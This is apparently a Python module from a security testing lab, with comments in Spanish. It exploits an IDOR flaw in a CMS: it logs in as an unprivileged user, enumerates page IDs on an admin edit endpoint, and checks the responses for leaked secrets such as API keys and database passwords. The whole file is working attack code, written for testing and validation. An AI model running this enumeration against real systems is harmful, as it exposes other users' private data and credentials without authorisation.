"""IDOR: un usuario sin privilegios enumera IDs de paginas y accede a
recursos privados de otros (notas de admin, secretos)."""
from attacks import exploit

KEY = "idor"
SHARED_SESSION = True   # requiere login user


# Marcadores de contenido privado/admin que un 'user' no deberia ver.
#
# "Página Privada" (con tilde) NO esta, a proposito. Es el titulo de la
# pagina privada del CMS, pero tambien es la ETIQUETA de la casilla del
# formulario de edicion (`cms/templates/admin/page_form.html`), asi que
# aparecia al abrir CUALQUIER pagina, publica o no. El vector acertaba
# igual —la privada trae ademas API_KEY, DB_PASSWORD y admin-notes—,
# pero `exploit.idor_impact` cuenta los ids cuyo cuerpo trae algun
# marcador, y contra el CMS reportaba «3 recursos privados» cuando solo
# hay uno: las dos paginas publicas contaban por la etiqueta. Lo destapo
# el control negativo del catalogo (`lab.control_validation`): con los
# ids de las paginas PUBLICAS el criterio tambien disparaba.
# Medido: ids_accesibles [1, 2, 3] -> [3]; la deteccion no cambia.
# `test_control_validation.py` exige que ningun marcador sea texto
# fijo de una plantilla de los objetivos.
INDICATORS = ["admin-notes", "API_KEY", "DB_PASSWORD", "STRIPE_SECRET",
              "Pagina Privada", "Notas privadas",
              "Notas del Admin", "sk-kirby", "secret_kirby"]


def run(attacker):
    attacker._start_clock()
    if not attacker._login_as("user", "password123"):
        return attacker._fail(
            KEY, f"{attacker.base_url}/admin/pages/edit/3",
            description="No se pudo autenticar como user.")

    ids = attacker.payloads(KEY) or [3]
    last_url = ""
    for pid in ids:
        url = f"{attacker.base_url}/admin/pages/edit/{pid}"
        last_url = url
        r = attacker._get(url)
        if r is None or r.status_code != 200:
            continue
        found = [i for i in INDICATORS if i in r.text]
        if found:
            result = attacker._ok(
                KEY, url, payload=f"id={pid} (recurso privado de admin)",
                snippet=f"User normal accedio a id={pid}: {', '.join(found)}",
                description="El endpoint no verifica propiedad ni rol; un "
                            "usuario sin privilegios lee paginas privadas "
                            "enumerando el ID.",
                evidence={"accessed_id": pid, "indicators_found": found,
                          "http_status": r.status_code},
            )
            # Un IDOR que expone un registro es un bug; uno que expone la
            # tabla entera es una fuga. La diferencia se mide enumerando.
            return exploit.attach(result, exploit.idor_impact(
                attacker,
                f"{attacker.base_url}/admin/pages/edit/{{id}}",
                INDICATORS))
    return attacker._fail(KEY, last_url, payload="id enumeration",
                          description="Ningun ID expuso contenido privado "
                                      "(control de acceso efectivo).")
